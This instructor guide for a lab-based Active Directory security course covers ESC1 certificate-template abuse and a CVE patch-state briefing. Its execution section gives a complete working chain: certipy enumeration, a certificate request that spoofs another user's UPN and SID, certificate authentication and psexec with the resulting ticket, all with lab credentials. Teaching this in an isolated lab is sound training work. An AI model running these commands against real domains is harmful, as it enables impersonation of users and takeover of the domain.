---
id: M10-INSTRUCTOR
title: M10 Instructor Guide
type: instructor-guide
status: validated
version: "1.0.0"
owner: TCOD
audience: [cadre]
export: exclude
last_reviewed: 2026-09-22
tags: [instructor-guide, active-directory, ad-cs, esc1, patch-state, lab-03]
module: M10
reviewers:
  - technical-reviewer
  - instructional-reviewer
approved_by: TCOD
release_date: 2026-09-22
---

# M10 Instructor Guide

> [!danger] Instructor-only
> This guide describes intended M10 attack-path objects, validation boundaries, and stop conditions. Do not include it in student exports.

## Instructor Preparation

Before delivery, the instructor must:

- read [[02-modules/M10-additional-ad-attacks/00-module-overview|M10 Module Overview]], [[02-modules/M10-additional-ad-attacks/02-student-notes|M10 Student Notes]], [[02-modules/M10-additional-ad-attacks/03-lab-integration|M10 Lab Integration]], [[02-modules/M10-additional-ad-attacks/04-instructor-checks|M10 Instructor Checks]], and [[02-modules/M10-additional-ad-attacks/05-references|M10 References]];
- validate LAB-03 using [[../../03-labs/LAB-03-play-ground/03-validation-checklist|LAB-03 Validation Checklist]];
- confirm that AD CS is installed, running, isolated, and unchanged from the approved lab baseline;
- confirm that the M10 course-control objects exist and are not accidentally introduced before M10;
- confirm that the assigned certificate workflow remains correct in all student-facing material;
- confirm that the approved primary validation identity is `g.fring` and that `j.pinkman` is reserved for optional instructor comparison;
- prepare a clean evidence-root path for M10 outputs and screenshots;
- decide whether the optional patch-state triage card will be assigned; and
- refresh the Part 2 vulnerability references before delivery.

## Required Environment State

M10 assumes LAB-03 already contains the following course-control objects for the whole LAB-03 lifecycle:

```text
m10.certuser
CODEC-M10-Cert-Enrollers
CODEC-M10-UserAuth
```

These objects are intentionally outside the Breaking Bad scenario naming pattern. Use that difference as a teaching point: they are M10 control objects, not normal scenario identities.

The M10 identity model is:

| Role | Identity or object | Use |
|---|---|---|
| Requester | `m10.certuser` | Low-privileged account used only for the approved M10 certificate workflow |
| Enrollment gate | `CODEC-M10-Cert-Enrollers` | Controlled group that grants the intended requester access to the template |
| Template | `CODEC-M10-UserAuth` | Deliberately vulnerable training template for the ESC1 case study |
| Primary validation identity | `g.fring` | Approved identity for the core proof |
| Comparison identity | `j.pinkman` | Optional instructor-directed comparison only |

The lab must support this explanation:

```text
m10.certuser does not know g.fring's password.
m10.certuser does not crack g.fring's hash.
m10.certuser does not reuse g.fring's existing credential material.
m10.certuser does not use M09 ticket-forgery material.
The certificate infrastructure issues authentication material that can represent g.fring.
```

## Time-Boxed Delivery Flow

| Segment | Time | Method | Instructor action                                                                                                     | Student activity                                                             |
|---|---:|---|---|---|
| M09 handoff and M10 boundary | 10 min | Discussion | Connect M09 credential/ticket material to M10 certificate issuance; restate stop conditions                           | State what M09 proved and what M10 changes                                   |
| AD CS identity-trust model | 15 min | Instruction | Explain certificates as identity material and AD CS as part of the identity control plane                             | Answer immediate-feedback questions                                          |
| ESC and ESC1 model | 15 min | Instruction / whiteboard | Define ESC labels, ESC1 conditions, and common misconceptions                                                         | Identify the three required ESC1 properties                                  |
| LAB-03 M10 setup and safety | 20 min | Brief / check | Introduce `m10.certuser`, `CODEC-M10-UserAuth`, `g.fring`, optional `j.pinkman`, evidence handling, and stop boundary | Record requester/target distinction                                          |
| Controlled ESC1 validation | 20 min | Guided practice | Direct the execution workflow and watch for scope expansion                                                           | Execute only directed workflow                                               |
| Evidence and optional comparison | 15 min | Practical / debrief | Validate evidence, optionally show `j.pinkman` comparison, and enforce stop condition                                 | Record evidence and interpretation                                           |
| Patch-state briefing | 15 min | Briefing | Use selected current/historical examples to show patch-state reasoning                                                | Extract component, exposure, prerequisite, impact, patch, evidence, boundary |
| M11 handoff | 10 min | Review | Ask readiness questions and connect M10 to M11                                                                        | Classify method families and state excluded actions                          |

### Compression guidance

If schedule pressure occurs, preserve:

1. M09-to-M10 distinction;
2. AD CS as identity material;
3. three ESC1 properties;
4. controlled `g.fring` validation;
5. evidence and stop condition; and
6. patch-state mental model.

Compress optional comparison and optional patch-state triage first.

## Segment Guidance

### 1. M09 handoff and M10 boundary

Use this board phrase:

```text
M09: Use exposed or forged authentication material.
M10: Get the environment to issue new authentication material.
```

Ask students to explain why hashes, Kerberos keys, tickets, and `NTDS.dit` material are sensitive. Then extend the model: a certificate can also become authentication material when domain services trust the mapping.

Boundary emphasis:

- M10 does not begin broad post-exploitation.
- M10 does not authorize arbitrary certificate requests.
- M10 does not modify CA or template state.
- M10 does not perform relay, persistence, or pivoting.

### 2. AD CS identity-trust model

Teach only the PKI detail required for the practical decision. Students do not need full CA administration.

Core concept:

```text
A certificate can be identity material.
```

Required explanation:

- AD CS can issue certificates in a Windows domain.
- Certificate templates define intended issuance conditions and purposes.
- Some issued certificates can be accepted for authentication.
- If issuance controls are wrong, the problem can become an Active Directory access problem.

### 3. ESC and ESC1 model

Define `ESC` as a certificate-service escalation pattern label. Avoid overloading students with the entire ESC taxonomy.

The M10 ESC1 case requires students to recognize this combination:

| Condition | Student language |
|---|---|
| Authentication-capable template | The issued certificate can be accepted as identity material |
| Requester can supply identity | The requester can ask for a different identity |
| Low-privileged enrollment path | The wrong requester can obtain the certificate |

Use this phrase:

```text
ESC1 is not about one weak password. ESC1 is about unsafe identity issuance.
```

### 4. LAB-03 setup and stop conditions

Introduce the lab objects only when M10 begins.

Approved practical scope:

```text
Requester:          m10.certuser
Template:           CODEC-M10-UserAuth
Primary identity:   g.fring
Optional identity:  j.pinkman, instructor-directed only
```

Stop condition:

```text
Certificate-based authentication as the approved identity was demonstrated, evidenced, explained, and stopped.
```

Instructor must stop students immediately if they attempt to:

- request certificates for unassigned identities;
- target `Administrator`, `krbtgt`, service accounts, or unrelated scenario users;
- modify the CA or template;
- perform relay or coercion;
- use the issued certificate for unrelated access;
- export or paste raw private key/PFX/certificate/ticket content into notes; or
- continue into M11-style operations.

### 5. Controlled ESC1 workflow

Keep the workflow deliberately narrow:

```text
1. Confirm the assigned requester identity.
2. Identify the assigned certificate template.
3. Confirm the template risk properties.
4. Request certificate material for the approved identity.
5. Use the issued certificate for one approved validation action.
6. Record evidence.
7. Stop.
```

#### Execution workflow:
Verify identity:
```bash
nxc smb 10.10.10.10 -d lospollos.local -u m10.certuser -p 'P@ssw0rd123!'
```

Find vulnerable template:
```bash
certipy-ad find \
  -u 'm10.certuser@lospollos.local' \
  -p 'P@ssw0rd123!' \
  -dc-ip 10.10.10.10 \
  -target lospollos.local \
  -ns 10.10.10.10 \
  -vulnerable
```

In case of resolution error:
```bash
sudo bash -c 'cat > /etc/resolv.conf <<EOF
nameserver 10.10.10.10
search lospollos.local
EOF'
```

Display the template:
```bash
cat 20260922063713_Certipy.txt
```

Expected output:
```
Certificate Authorities
  0
    CA Name                             : lospollos-HERMANOS-DC-CA
    DNS Name                            : hermanos-dc.lospollos.local
    Certificate Subject                 : CN=lospollos-HERMANOS-DC-CA, DC=lospollos, DC=local
    Certificate Serial Number           : 71C7A90135E94F8547C4275452A57AA1
    Certificate Validity Start          : 2026-07-15 16:38:40+00:00
    Certificate Validity End            : 2125-07-15 16:48:40+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Permissions
      Owner                             : LOSPOLLOS.LOCAL\Administrators
      Access Rights
        ManageCa                        : LOSPOLLOS.LOCAL\Administrators
                                          LOSPOLLOS.LOCAL\Domain Admins
                                          LOSPOLLOS.LOCAL\Enterprise Admins
        ManageCertificates              : LOSPOLLOS.LOCAL\Administrators
                                          LOSPOLLOS.LOCAL\Domain Admins
                                          LOSPOLLOS.LOCAL\Enterprise Admins
        Enroll                          : LOSPOLLOS.LOCAL\Authenticated Users
Certificate Templates
  0
    Template Name                       : CODEC-M10
    Display Name                        : CODEC-M10
    Certificate Authorities             : lospollos-HERMANOS-DC-CA
    Enabled                             : True
    Client Authentication               : True
    Enrollment Agent                    : False
    Any Purpose                         : False
    Enrollee Supplies Subject           : True
    Certificate Name Flag               : EnrolleeSuppliesSubject
    Enrollment Flag                     : IncludeSymmetricAlgorithms
                                          PublishToDs
    Private Key Flag                    : ExportableKey
    Extended Key Usage                  : Client Authentication
                                          Secure Email
                                          Encrypting File System
    Requires Manager Approval           : False
    Requires Key Archival               : False
    Authorized Signatures Required      : 0
    Schema Version                      : 2
    Validity Period                     : 1 year
    Renewal Period                      : 6 weeks
    Minimum RSA Key Length              : 2048
    Template Created                    : 2026-09-22T10:30:03+00:00
    Template Last Modified              : 2026-09-22T10:30:05+00:00
    Permissions
      Enrollment Permissions
        Enrollment Rights               : LOSPOLLOS.LOCAL\M10-Cert-Users
                                          LOSPOLLOS.LOCAL\Domain Admins
                                          LOSPOLLOS.LOCAL\Domain Users
                                          LOSPOLLOS.LOCAL\Enterprise Admins
      Object Control Permissions
        Owner                           : LOSPOLLOS.LOCAL\Administrator
        Full Control Principals         : LOSPOLLOS.LOCAL\Domain Admins
                                          LOSPOLLOS.LOCAL\Enterprise Admins
        Write Owner Principals          : LOSPOLLOS.LOCAL\Domain Admins
                                          LOSPOLLOS.LOCAL\Enterprise Admins
        Write Dacl Principals           : LOSPOLLOS.LOCAL\Domain Admins
                                          LOSPOLLOS.LOCAL\Enterprise Admins
        Write Property Enroll           : LOSPOLLOS.LOCAL\Domain Admins
                                          LOSPOLLOS.LOCAL\Domain Users
                                          LOSPOLLOS.LOCAL\Enterprise Admins
    [+] User Enrollable Principals      : LOSPOLLOS.LOCAL\M10-Cert-Users
                                          LOSPOLLOS.LOCAL\Domain Users
    [!] Vulnerabilities
      ESC1                              : Enrollee supplies subject and template allows client authentication.
```

Find Domain SID

```bash
nxc ldap 10.10.10.10 -d lospollos.local -u w.white -p "Password1" --get-sid
```

Find RID (relative identifier) for our target:
```bash
impacket-samrdump lospollos.local/m10.certuser:'P@ssw0rd123!'@10.10.10.10
```

Example RIDs
```text
Found user: Administrator, uid = 500
Found user: Guest, uid = 501
Found user: krbtgt, uid = 502
Found user: g.fring, uid = 1103
Found user: superlab_svc, uid = 1104
Found user: w.white, uid = 1105
Found user: j.pinkman, uid = 1106
Found user: svc_printer, uid = 1109
Found user: ehrmantraut, uid = 1113
Found user: super.admin, uid = 1114
Found user: m10.certuser, uid = 1116
```

Construct final target SID:
```
DOMAIN SID + RID
```

Request Certificate (ESC1 + SID)
```bash
certipy-ad req \
  -u 'm10.certuser@lospollos.local' \
  -p 'P@ssw0rd123!' \
  -dc-ip 10.10.10.10 \
  -dc-host HERMANOS-DC.lospollos.local \
  -target HERMANOS-DC.lospollos.local \
  -ca 'lospollos-HERMANOS-DC-CA' \
  -template 'CODEC-M10' \
  -upn 'g.fring@lospollos.local' \
  -sid 'S-1-5-21-2146669661-3929778639-2536249391-1103' \
  -debug
```

Authenticate using certificate:
```bash
certipy-ad auth -pfx g.fring.pfx -dc-ip 10.10.10.10 
```

Use TGT:
```bash
export KRB5CCNAME=g.fring.ccache
impacket-psexec -k -no-pass -dc-ip 10.10.10.10 hermanos-dc.lospollos.local
```

Netexec with pfx:
```bash
nxc smb 10.10.10.10 \
  -d lospollos.local \
  -u g.fring \
  --pfx-cert g.fring.pfx \
  --kdcHost 10.10.10.10
```

### 6. Evidence and optional comparison

Required evidence fields:

| Field                        | Required value                                          |
| ---------------------------- | ------------------------------------------------------- |
| Source system                | Approved student source system                          |
| Requester                    | `m10.certuser`                                          |
| Template                     | `CODEC-M10`                                             |
| Requested identity           | `g.fring` or instructor-approved identity               |
| Validation target            | Instructor-approved LAB-03 target                       |
| Result                       | Success, failure, or controlled partial result          |
| Sensitive artifact reference | File path or placeholder reference only                 |
| Interpretation               | Why this proves certificate-based identity substitution |
| Stop note                    | Confirmation that no further action was taken           |

Optional comparison:

```bash
certipy-ad req \
  -u 'm10.certuser@lospollos.local' \
  -p 'P@ssw0rd123!' \
  -dc-ip 10.10.10.10 \
  -dc-host HERMANOS-DC.lospollos.local \
  -target HERMANOS-DC.lospollos.local \
  -ca 'lospollos-HERMANOS-DC-CA' \
  -template 'CODEC-M10' \
  -upn 'j.pinkman@lospollos.local' \
  -sid 'S-1-5-21-2146669661-3929778639-2536249391-1106' \
  -debug
```

Use `j.pinkman` only to show that the issue is not tied to `g.fring`. Do not turn the comparison into a second full student practical unless the cohort is ahead, the core proof is complete, and the stop condition remains enforceable.

### 7. Patch-state briefing

Part 2 is informational.

The objective is not to exploit current Windows vulnerabilities. The objective is to learn how to quickly determine whether a vulnerability is **relevant, reachable, mitigated, or already patched**.

A CVE number by itself does not tell you whether a system is vulnerable.

A useful assessment asks:

```text
Component:
What product, service, or protocol is affected?

Exposure:
Can the relevant interface be reached from the approved source?

Precondition:
What version, role, configuration, access level, or user state is required?

Impact:
What could happen if the vulnerable condition is present?

Patch or hardening:
What update, mitigation, configuration change, or policy reduces the risk?

Evidence:
What observation supports the conclusion without executing an exploit?
```

---

#### Attacker and defender perspectives

An attacker and a defender can look at the same vulnerability differently.

**Attacker perspective**

The important questions are:

- Is the affected component present?
- Can it be reached?
- Does the required access condition exist?
- Is the system old enough or configured in a way that may make the vulnerability relevant?
- What type of impact could the vulnerability provide?

This does **not** mean attempting exploitation.

The result might simply be:

```text
Windows Server 2025
        ↓
Domain Controller
        ↓
Netlogon present
        ↓
Relevant network path reachable
        ↓
Patch state must be checked
```

**Defender perspective**

The defender asks:
- Is the product still supported?
- Is the required security update installed?
- Is a hardening feature enabled?
- Can unnecessary exposure be reduced?
- Are there logs or configuration values that confirm the intended state?

The same investigation may therefore end with:

```text
Component identified
        ↓
Affected version checked
        ↓
Current update confirmed
        ↓
Exposure reviewed
        ↓
No exploitation required
```

---

### Recent Windows examples

The following examples demonstrate different types of vulnerability reasoning.

They are **briefing cases only**. No proof-of-concept code, exploit execution, downgrade, security-control bypass, or service-impact testing is part of this section.

---

#### Case 1 — CVE-2026-41089: Windows Netlogon RCE

**Component**

Windows Netlogon on Windows Server systems.

**Why it matters**

Microsoft describes the issue as a stack-based buffer overflow that can allow an unauthenticated attacker to execute code over the network. Windows Server releases including Server 2016, 2019, 2022, and 2025 are represented in the affected-version data.

**Attacker perspective**

The important questions are:

- Is the target a Windows Server system?
- Is Netlogon relevant to the server role?
- Can the necessary network service be reached?
- Is the server below the vendor's fixed build level?

The vulnerability being classified as remote does not automatically mean that every Windows machine is exposed.

**Defender perspective**

Verify that supported servers have received the applicable Microsoft security updates and confirm that sensitive domain-controller services are not unnecessarily exposed outside trusted network segments.

**Safe evidence**

- Windows Server version and OS build
- installed-update state
- server role
- firewall or segmentation configuration
- Microsoft/NVD advisory review

**Impact class:** Remote Code Execution  
**Required access:** Network / unauthenticated  
**Course boundary:** Reference only — no exploit execution

---

#### Case 2 — CVE-2025-49716: Netlogon RPC hardening

This case demonstrates that two vulnerabilities affecting the same Windows component can have very different consequences.

**Component**

Netlogon RPC on Active Directory domain controllers.

**Why it matters**

Microsoft states that unauthenticated Netlogon RPC requests could consume domain-controller memory and cause a denial of service. Microsoft introduced hardening in Windows Server updates during 2025 and later added audit and enforcement controls.

**Attacker perspective**

The interesting condition is unauthenticated access to the affected Netlogon RPC functionality.

The expected impact is availability rather than direct code execution.

**Defender perspective**

The primary controls are:

- keep domain controllers current;
- use the hardened Netlogon behavior;
- identify legacy applications that still rely on unauthenticated RPC;
- investigate compatibility issues rather than permanently weakening enforcement.

Microsoft documents Netlogon events **9015** and **9016** for enforcement and audit observations on applicable systems.

**Safe evidence**

- Windows update state
- Netlogon policy state
- Security-Netlogon event logs
- application compatibility observations

**Impact class:** Denial of Service  
**Required access:** Network / unauthenticated  
**Course boundary:** Briefing only — no service-impact testing

---

#### Case 3 — CVE-2026-50656: Microsoft Defender / RoguePlanet

Not every important Windows vulnerability targets a network service.

**Component**

Microsoft Malware Protection Engine used by Microsoft Defender.

**Why it matters**

CVE-2026-50656 is an elevation-of-privilege vulnerability affecting older Microsoft Malware Protection Engine versions. Microsoft identifies versions before **1.1.26060.3008** as affected.

Microsoft's Defender release documentation records engine **1.1.26060.3008**, released on 30 June 2026, as addressing CVE-2026-50656.

**Attacker perspective**

This is different from the Netlogon case.

The relevant questions are:

- Does the attacker already have local access?
- Is Microsoft Defender using an affected engine?
- Is the endpoint update mechanism working?

The vulnerability is therefore more relevant after initial access than during initial network discovery.

**Defender perspective**

Ensure that Defender platform, engine, and security-intelligence updates are functioning normally.

Security software itself should be treated as privileged software that requires patch management.

**Safe evidence**

- Defender engine version
- Defender update state
- endpoint-management status
- vendor advisory review

**Impact class:** Elevation of Privilege  
**Required access:** Local / low-privileged user  
**Course boundary:** Reference only — no Defender manipulation or privilege-escalation testing

---

#### Case 4 — CVE-2026-45585: YellowKey / BitLocker security-feature bypass

This example demonstrates why **preconditions** are important.

**Component**

Windows BitLocker protection.

**Why it matters**

Microsoft tracks YellowKey as CVE-2026-45585, a BitLocker security-feature bypass requiring physical access. Microsoft's published information specifically notes that systems using **TPM+PIN** are not exploitable through this condition.

Affected Windows builds were subsequently superseded by security updates; for example, Microsoft's June 2026 Windows 11 cumulative update moved Windows 11 24H2 and 25H2 to builds 26100.8655 and 26200.8655.

**Attacker perspective**

The first question is not:

> Is BitLocker enabled?

The better questions are:

```text
Is the affected Windows version present?
        +
Does the attacker have physical access?
        +
What BitLocker authentication method is configured?
```

A vulnerability requiring physical possession of a device has a very different exposure model from a remotely accessible domain-controller vulnerability.

**Defender perspective**

Review:

- operating-system patch level;
- BitLocker deployment;
- TPM-only versus stronger pre-boot authentication requirements;
- physical-security requirements for mobile systems.

**Safe evidence**

- Windows version/build
- update state
- BitLocker configuration
- endpoint-management policy

**Impact class:** Security Feature Bypass  
**Required access:** Physical  
**Course boundary:** Reference only — no boot-media or BitLocker-bypass testing

---

#### Case 5 — CVE-2026-62832: Windows User Profile Service / LegacyHive

This example demonstrates that vulnerability status can change rapidly.

LegacyHive was initially discussed publicly before the vulnerability had a finalized vendor tracking record. It is now tracked as **CVE-2026-62832**.

**Component**

Windows User Profile Service.

**Why it matters**

Microsoft's CVE record describes an improper link-resolution condition that can allow an authorized local attacker to elevate privileges. The published affected-version information includes Windows desktop systems as well as Windows Server 2022 and Windows Server 2025.

**Attacker perspective**

The vulnerability requires existing local access.

That makes it relevant to post-compromise privilege escalation rather than initial remote access.

**Defender perspective**

Verify that Windows systems are running builds at or above Microsoft's fixed versions or, preferably, current supported cumulative updates.

This case also demonstrates an important vulnerability-management lesson:

```text
Public report
      ↓
Vendor investigation
      ↓
CVE assignment
      ↓
Affected versions identified
      ↓
Security update released
      ↓
Course material updated
```

Do not assume that information published during the first few days of a vulnerability remains accurate.

**Safe evidence**

- OS edition and build
- update history
- Microsoft advisory
- endpoint-management compliance

**Impact class:** Elevation of Privilege  
**Required access:** Local / authenticated  
**Course boundary:** Reference only — no privilege-escalation testing

---

### What the examples teach

Do not treat all vulnerabilities equally.

Compare these cases:

|Case|Main condition|Impact|
|---|---|---|
|CVE-2026-41089|Network access to affected Windows Server|Remote Code Execution|
|CVE-2025-49716|Network access to affected Netlogon RPC|Denial of Service|
|CVE-2026-50656|Existing local low-privileged access|Elevation of Privilege|
|CVE-2026-45585|Physical access plus affected BitLocker configuration|Security Feature Bypass|
|CVE-2026-62832|Existing authenticated local access|Elevation of Privilege|

The CVE number is only the beginning of the assessment.

---

#### Patch state is more than "patched / unpatched"

Real environments may contain:

```text
Updated and protected
Updated but temporary compatibility setting enabled
Patch installed but required hardening not enabled
Affected software present but interface not reachable
Vulnerable version present on an isolated system
Unsupported operating system
Unknown state because evidence is incomplete
```

A professional assessment should therefore describe the actual condition rather than simply writing:

```text
VULNERABLE
```

For example:

```text
Component:
Windows Netlogon

Exposure:
Service is present on the domain controller and reachable from the
approved internal network.

Precondition:
Server build must be compared against the vendor's affected versions.

Impact:
Remote code execution if the vulnerable condition exists.

Patch or hardening:
Install the applicable Microsoft security update and maintain network
segmentation around domain-controller services.

Evidence:
OS build, update history, server role, firewall policy, and Microsoft
security advisory.

Conclusion:
Patch state requires verification. No exploit execution is necessary.
```

---

### Safe evidence hierarchy

Prefer evidence that answers the question without modifying the target.

Good examples include:

1. vendor security advisory;
2. operating-system version or build;
3. installed-update state;
4. application or engine version;
5. configuration or policy review;
6. firewall and exposure review;
7. relevant Windows event logs;
8. instructor-provided observations.

Do **not** run an exploit simply to prove that a patch is missing.

If the vendor states that a particular build is affected and the system is running that build, the version state itself may already provide the evidence required for this activity.

---

### Optional activity — Patch-State Triage Card

Select one or two instructor-approved cases and complete the:

```text
M10 PATCH-STATE TRIAGE CARD
```

For each case, identify:

- the affected component;
- why it matters to Active Directory or Windows security;
- the impact class;
- the required access;
- the relevant patch or mitigation;
- the safest evidence source;
- whether the case is practical, briefing-only, reference-only, or excluded.

Finish with one sentence explaining the course boundary.

Example:

```text
This vulnerability is briefing-only because its relevance can be
determined from the operating-system build, configuration, and vendor
advisory without executing exploit code.
```

This activity is optional enrichment and is not graded as defender-course performance.

---

> [!important]  
> Vulnerability information changes. A CVE that is unpatched today may have a security update tomorrow, affected-version information may be revised, and temporary mitigations may later become permanent enforcement.
> 
> Instructors must therefore revalidate vendor status, affected versions, mitigation guidance, and publication dates before each delivery.

**Briefing status:** verified against currently available sources on **22 September 2026**.

### 8. M11 handoff

Close with this transition:

```text
M10:
What other AD attack paths exist, and what evidence decides whether they apply?

M11:
How do we operate after access exists, especially when reachability is limited?
```

Confirm students can state that M11 owns pivoting, tunneling, persistence boundaries, cleanup, and restoration.

## Key Teaching Points

- AD CS is part of the Active Directory identity control plane when certificates can be used for authentication.
- ESC1 is a template and enrollment trust failure, not a password weakness.
- The requester identity and the represented identity are different.
- A successful ESC1 proof does not authorize arbitrary certificate collection.
- Evidence should prove the trust failure, not expose reusable authentication material.
- Patch-state analysis is evidence work; exploit names are not evidence.
- Optional current-vulnerability examples require delivery-time validation.
- M10 stops before pivoting, persistence, and broad post-exploitation.

## Demonstrations

### Demonstration 1 — ESC1 controlled validation

**Purpose:** Demonstrate that a controlled low-privileged requester can obtain authentication material for an approved identity through an unsafe certificate template.

**Setup:** LAB-03 validated; `m10.certuser`, `CODEC-M10-Cert-Enrollers`, `CODEC-M10-UserAuth`, and approved validation identity confirmed.

**Steps:** Use only the authorized workflow and live instructor direction. Do not publish resolved syntax in course source.

**Expected result:** The resulting authentication context reflects the approved identity rather than the requester.

**Stop condition:** Evidence collected and interpreted; no further access use.

**Troubleshooting:** Use [[assets/demonstrations/m10-fallback-output-map|M10 Fallback Output Map]]. If the lab cannot support the proof safely, switch to instructor-provided sanitized output and require students to interpret the same evidence fields.

### Demonstration 2 — Optional `j.pinkman` comparison

**Purpose:** Reinforce that the risk is not tied to one specific account.

**Setup:** Complete core `g.fring` proof first.

**Steps:** Use the optional comparison workflow only when the instructor directs it.

**Expected result:** Students explain that the unsafe property is identity selection through the template.

**Stop condition:** Single comparison observation complete; do not expand to arbitrary identities.

### Demonstration 3 — Patch-state briefing

**Purpose:** Show how recent/historical AD-relevant vulnerability examples are triaged without exploit execution.

**Setup:** Refresh references and select two to four cases that match the current delivery date.

**Steps:** For each case, extract affected component, exposure, prerequisite, impact, patch/mitigation question, safe evidence, and course boundary.

**Expected result:** Students understand why a patched Server 2022 lab is not a failed exploit demo; it is evidence that patch state matters.

**Stop condition:** No public PoC review, no exploit execution, no downgrade, no service weakening.

## Questions to Ask

Use [[02-modules/M10-additional-ad-attacks/04-instructor-checks|M10 Instructor Checks]]. Priority questions:

1. What makes a certificate identity material in this module?
2. What three properties make ESC1 meaningful here?
3. Why does `m10.certuser` not need `g.fring`'s password?
4. What evidence proves the resulting identity context?
5. Why is a famous exploit name not enough for Part 2?
6. Where does M10 stop and M11 begin?

## Safety and Authorization

Restate the boundary immediately before the practical:

- assigned LAB-03 environment only;
- assigned requester only;
- approved identity only;
- approved validation action only;
- no arbitrary identities;
- no CA/template modification;
- no relay;
- no persistence;
- no pivoting;
- no public exploit execution in Part 2; and
- no sensitive material in general notes.

## Lab Launch and Debrief

Use [[02-modules/M10-additional-ad-attacks/03-lab-integration|M10 Lab Integration]] for environment requirements. The authoritative lab reference is [[../../03-labs/LAB-03-play-ground/02-quick-reference|LAB-03 Quick Reference]] for students and [[../../03-labs/LAB-03-play-ground/03-validation-checklist|LAB-03 Validation Checklist]] for cadre.

Debrief prompts:

- What did the requester control?
- What did the requester not know?
- What did the CA issue?
- What identity did the validation prove?
- Why does the result differ from password cracking?
- Why does the result differ from hash reuse?
- Why does the result differ from ticket forgery?
- Why did we stop?

## End-of-Module Review

Mark the module complete when students can:

- state the M10 operating boundary;
- explain certificates as authentication material;
- identify the ESC1 properties;
- complete or interpret the controlled validation;
- record evidence without raw sensitive material;
- explain patch-state applicability; and
- state the M11 handoff.
